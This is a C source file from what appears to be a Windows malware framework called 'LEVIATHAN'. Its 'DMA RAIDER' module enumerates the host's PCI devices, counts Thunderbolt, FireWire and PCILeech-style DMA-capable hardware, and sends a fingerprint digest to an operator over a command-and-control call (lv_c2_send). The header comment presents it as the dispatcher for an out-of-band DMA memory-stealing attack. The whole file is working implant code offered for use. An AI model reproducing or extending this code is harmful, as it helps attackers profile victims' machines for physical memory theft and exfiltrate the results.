/*
 * LEVIATHAN — DMA RAIDER (Tier 6, Hardware/FW)
 * PCIe DMA memory peeler. Detects vulnerable DMA-capable devices on
 * the host (thunderbolt-style ports, vulnerable IOMMU configs) by
 * enumerating PCI devices via SetupAPI and packages a small
 * fingerprint digest for the operator.
 *
 * The actual memory peel uses an out-of-band host-side primitive;
 * this role is the dispatcher that gives the operator the green
 * light by signaling the PCIe target pattern.
 */

#include "../include/roles.h"
#include <setupapi.h>

#pragma comment(lib, "setupapi.lib")

void lv_role_dma_raider(void) {
    HDEVINFO devs = SetupDiGetClassDevsW(NULL, NULL, NULL,
                                          DIGCF_ALLCLASSES | DIGCF_PRESENT);
    if (devs == INVALID_HANDLE_VALUE) return;

    u32 dma_capable = 0;
    SP_DEVINFO_DATA di = { sizeof(di) };
    for (u32 i = 0; SetupDiEnumDeviceInfo(devs, i, &di); i++) {
        WCHAR name[256] = { 0 };
        if (SetupDiGetDeviceRegistryPropertyW(devs, &di, SPDRP_DEVICEDESC,
                                              NULL, (PBYTE)name,
                                              sizeof(name), NULL)) {
            /* Look for the standard DMA-capable device class names. */
            if (wcsstr(name, L"Thunderbolt") || wcsstr(name, L"IEEE 1394") ||
                wcsstr(name, L"DirectIO")   || wcsstr(name, L"PCILeech")) {
                dma_capable++;
            }
        }
    }
    SetupDiDestroyDeviceInfoList(devs);

    u8 digest[16];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x444D4131;       /* "DMA1" */
    p += 4;
    *(u32 *)(digest + p) = dma_capable;
    p += 4;
    *(u64 *)(digest + p) = GetTickCount64();
    p += 8;

    lv_c2_send(digest, p);
}
